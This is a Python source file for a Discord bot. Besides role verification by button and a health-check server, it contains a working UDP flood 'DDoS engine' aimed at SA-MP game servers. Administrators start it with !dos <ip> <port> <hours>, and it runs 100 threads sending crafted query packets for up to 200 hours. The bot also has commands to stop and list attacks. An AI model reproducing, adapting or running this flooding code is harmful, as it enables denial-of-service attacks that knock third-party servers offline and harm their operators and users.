import discord
from discord.ext import commands
from discord import app_commands
import os
import json
import random
import socket
import threading
import time
from datetime import datetime, timedelta
from dotenv import load_dotenv

load_dotenv()

TOKEN = os.getenv("TOKEN")
PORT = int(os.getenv("PORT", "8000"))
CONFIG_FILE = "config.json"
HIJAU = 0x2ecc71
MERAH = 0xe74c3c

def load_config():
    if os.path.exists(CONFIG_FILE):
        with open(CONFIG_FILE, "r") as f:
            return json.load(f)
    return {}

def save_config(data):
    with open(CONFIG_FILE, "w") as f:
        json.dump(data, f, indent=2)

def embed(teks, warna):
    return discord.Embed(description=teks, color=warna)

# ==================== DDoS ENGINE ====================
Pacotes = [
    bytes.fromhex("53414d5090d91d4d611e700a465b00"),  # p
    bytes.fromhex("53414d509538e1a9611e63"),          # c
    bytes.fromhex("53414d509538e1a9611e69"),          # i
    bytes.fromhex("53414d509538e1a9611e72"),          # r
    bytes.fromhex("081e62da"),                        # cookie 7796
    bytes.fromhex("081e77da"),                        # cookie 7777
    bytes.fromhex("081e4dda"),                        # cookie 7771
    bytes.fromhex("021efd40"),                        # cookie 7784
    bytes.fromhex("021efd40"),                        # cookie 1111
    bytes.fromhex("081e7eda"),                        # cookie 1111 alt
]

THREAD_COUNT = 100
THREAD_SPACING = 0.1  # 100ms antar spawn thread
MAX_DURATION_SEC = 200 * 3600

active_attacks = {}  # key: "ip:port" -> {"start", "end", "stop"}


def attack_worker(ip, port, stop_event):
    while not stop_event.is_set():
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            msg = Pacotes[random.randrange(0, 3)]
            sock.sendto(msg, (ip, port))
            if port == 7777:
                sock.sendto(Pacotes[5], (ip, port))
            elif port == 7796:
                sock.sendto(Pacotes[4], (ip, port))
            elif port == 7771:
                sock.sendto(Pacotes[6], (ip, port))
            elif port == 7784:
                sock.sendto(Pacotes[7], (ip, port))
            elif port == 1111:
                sock.sendto(Pacotes[9], (ip, port))
            sock.close()
        except OSError:
            time.sleep(0.01)
        except Exception:
            pass


def start_attack(ip, port, duration_sec, log_cb):
    key = f"{ip}:{port}"
    if key in active_attacks:
        return {"ok": False, "reason": "Attack untuk target ini sudah berjalan."}

    stop_event = threading.Event()
    end_time = time.time() + duration_sec
    active_attacks[key] = {
        "start": time.time(),
        "end": end_time,
        "stop": stop_event,
    }

    log_cb(f"Ataque iniciado no ip: {ip} e Porta: {port} | Durasi: {duration_sec}s")

    threads = []
    for x in range(THREAD_COUNT):
        t = threading.Thread(target=attack_worker, args=(ip, port, stop_event), daemon=True)
        t.start()
        threads.append(t)
        time.sleep(THREAD_SPACING)

    def watchdog():
        while not stop_event.is_set():
            if time.time() >= end_time:
                stop_event.set()
                break
            time.sleep(1)
        active_attacks.pop(key, None)
        log_cb(f"Ataque para ip {ip}:{port} foi parado.")

    threading.Thread(target=watchdog, daemon=True).start()
    return {"ok": True, "key": key, "end": end_time}


def stop_attack(ip, port):
    key = f"{ip}:{port}"
    st = active_attacks.get(key)
    if not st:
        return False
    st["stop"].set()
    return True


# ==================== DISCORD BOT ====================
intents = discord.Intents.default()
intents.guilds = True
intents.members = True  # FIX: sebelumnya guild_members (invalid di discord.py v2)
intents.guild_messages = True
intents.message_content = True

bot = commands.Bot(command_prefix="!", intents=intents)


@bot.event
async def on_ready():
    print(f"Logged in as {bot.user} (ID: {bot.user.id})")
    print(f"Connected to {len(bot.guilds)} server(s)")
    await bot.change_presence(activity=discord.Activity(type=discord.ActivityType.playing, name="verifikasi Role | !setup @role"))


@bot.event
async def on_interaction(interaction: discord.Interaction):
    if not interaction.is_component() or interaction.data.get("custom_id") != "verify_button":
        return
    if not interaction.guild:
        return
    try:
        await interaction.response.defer(ephemeral=True)
        guild = interaction.guild
        member = interaction.user

        async def dm(e):
            try:
                await member.send(embed=e)
                await interaction.delete_original_response()
            except Exception:
                await interaction.followup.send(embed=e, ephemeral=True)

        role_id = load_config().get(str(guild.id))
        if not role_id:
            return await dm(embed("❌ Role verifikasi belum diatur. Minta admin Untuk men set up Role`.", MERAH))

        role = guild.get_role(int(role_id))
        if not role:
            return await dm(embed("❌ Role tidak ditemukan di server. Minta admin jalankan `!setup @role` ulang.", MERAH))

        if role in member.roles:
            return await dm(embed("✅ Kamu sudah MENDAPATKAN ROLE", HIJAU))

        try:
            await member.add_roles(role, reason="Verifikasi tombol")
        except Exception:
            return await dm(embed("❌ Bot tidak punya izin untuk memberikan role. Pastikan posisi role bot lebih tinggi dari role yang dituju.", MERAH))

        e = embed(
            f"Halo {member}, kamu berhasil diverifikasi di **{guild.name}**!\n\nRole **{role.name}** telah diberikan. Selamat bergabung! 🎉",
            HIJAU,
        )
        e.title = "✅ Verifikasi Berhasil!"
        e.set_footer(text=guild.name)
        if guild.icon:
            e.set_thumbnail(url=guild.icon.url)
        await dm(e)
        print(f"Verified: {member} ({member.id}) → {role.name} ({role.id})")
    except Exception as err:
        print("Gagal verifikasi:", err)


@bot.event
async def on_message(msg: discord.Message):
    if msg.author.bot or not msg.guild:
        return

    # !dos <ip> <port> <jam>
    if msg.content.startswith("!dos "):
        if not msg.author.guild_permissions.administrator:
            return await msg.reply("❌ Kamu tidak punya izin untuk perintah ini.")
        parts = msg.content.split()
        if len(parts) < 4:
            return await msg.reply("❌ Cara pakai: `!dos <ip> <port> <jam>`\nContoh: `!dos 64.235.37.34 7003 1` (1 jam)")
        ip, port_str, jam_str = parts[1], parts[2], parts[3]
        import re
        if not re.match(r"^(\d{1,3}\.){3}\d{1,3}$", ip):
            return await msg.reply("❌ Format IP tidak valid. Contoh: `64.235.37.34`")
        try:
            port = int(port_str)
            jam = int(jam_str)
        except ValueError:
            return await msg.reply("❌ Port dan jam harus angka.")
        if port < 1 or port > 65535:
            return await msg.reply("❌ Port harus antara 1 dan 65535.")
        if jam < 1 or jam > 200:
            return await msg.reply("❌ Durasi harus antara 1 dan 200 jam.")

        duration_sec = jam * 3600
        res = start_attack(ip, port, duration_sec, lambda log: print(f"[DOS] {log}"))
        if not res["ok"]:
            return await msg.reply(f"❌ {res['reason']}")

        e = embed(
            f"🚀 **DDoS dimulai**\n\n"
            f"**Target:** {ip}:{port}\n"
            f"**Durasi:** {jam} jam ({duration_sec} detik)\n"
            f"**Thread:** {THREAD_COUNT}\n"
            f"**Rate:** ~{THREAD_COUNT * 100} pps\n"
            f"**Estimasi selesai:** <t:{int(res['end'])}:R>\n\n"
            f"Gunakan `!dosstop {ip} {port}` untuk berhenti manual.",
            HIJAU,
        )
        e.title = "🔥 SA-MP Exploit Started"
        e.set_footer(text="SANZZLUA BOT")
        return await msg.reply(embed=e)

    # !dosstop <ip> <port>
    if msg.content.startswith("!dosstop "):
        if not msg.author.guild_permissions.administrator:
            return await msg.reply("❌ Kamu tidak punya izin untuk perintah ini.")
        parts = msg.content.split()
        if len(parts) < 3:
            return await msg.reply("❌ Cara pakai: `!dosstop <ip> <port>`")
        stopped = stop_attack(parts[1], int(parts[2]))
        if stopped:
            return await msg.reply(f"✅ Attack ke {parts[1]}:{parts[2]} dihentikan.")
        return await msg.reply(f"❌ Tidak ada attack aktif ke {parts[1]}:{parts[2]}.")

    # !doslist
    if msg.content == "!doslist":
        if not msg.author.guild_permissions.administrator:
            return await msg.reply("❌ Kamu tidak punya izin untuk perintah ini.")
        if not active_attacks:
            return await msg.reply("📭 Tidak ada attack aktif.")
        lines = []
        for k, st in active_attacks.items():
            sisa = max(0, int((st["end"] - time.time()) / 60))
            lines.append(f"• `{k}` — sisa {sisa} menit")
        e = embed(f"🔥 **Attack Aktif ({len(active_attacks)})**\n\n" + "\n".join(lines), HIJAU)
        e.title = "DDoS Active"
        return await msg.reply(embed=e)

    # !setup @role
    if msg.content.startswith("!setup"):
        async def balas(teks, detik):
            k = await msg.channel.send(teks)
            await discord.utils.sleep_until(datetime.utcnow() + timedelta(seconds=detik))
            try:
                await k.delete()
            except Exception:
                pass

        try:
            if not msg.author.guild_permissions.administrator:
                return await balas("❌ Kamu tidak punya izin untuk perintah ini.", 5)
            parts = msg.content.split(maxsplit=1)
            teks = parts[1] if len(parts) > 1 else ""
            if not teks:
                return await balas("❌ Cara pakai: `!setup @role` — mention role yang ingin diberikan saat verifikasi.", 8)
            import re
            m = re.match(r"^(?:<@&)?(\d{17,20})>?$", teks)
            role = msg.guild.get_role(int(m.group(1))) if m else discord.utils.get(msg.guild.roles, name=teks)
            if not role:
                return await balas("❌ Role tidak ditemukan. Pastikan kamu mention rolenya langsung, contoh: `!setup @Member`", 8)

            config = load_config()
            config[str(msg.guild.id)] = role.id
            save_config(config)

            e = embed(
                f"Selamat datang di **{msg.guild.name}**!\n\nTekan tombol di bawah untuk memverifikasi diri kamu dan akan MENDAPATKAN ROLE",
                HIJAU,
            )
            e.title = "🔒 Verifikasi ROLE"
            e.set_footer(text=f"{msg.guild.name} • Sistem Verifikasi ©SANZZLUA")
            if msg.guild.icon:
                e.set_thumbnail(url=msg.guild.icon.url)

            view = discord.ui.View(timeout=None)
            btn = discord.ui.Button(label="✅ Verifikasi", style=discord.ButtonStyle.success, custom_id="verify_button")
            view.add_item(btn)

            try:
                await msg.delete()
            except Exception:
                print("Tidak bisa hapus pesan (butuh izin Manage Messages)")
            await msg.channel.send(embed=e, view=view)
        except Exception as err:
            print(err)
            await balas(f"❌ Terjadi kesalahan: {err}", 8)

# Health server (optional)
from http.server import HTTPServer, BaseHTTPRequestHandler
class H(BaseHTTPRequestHandler):
    def do_GET(self):
        if self.path in ("/", "/healthz"):
            self.send_response(200)
            self.end_headers()
            self.wfile.write(b"OK")
        else:
            self.send_response(404)
            self.end_headers()
            self.wfile.write(b"Not found")
    def log_message(self, *args):
        pass

def run_health():
    HTTPServer(("0.0.0.0", PORT), H).serve_forever()

threading.Thread(target=run_health, daemon=True).start()
print(f"Health server running on port {PORT}")

bot.run(TOKEN)
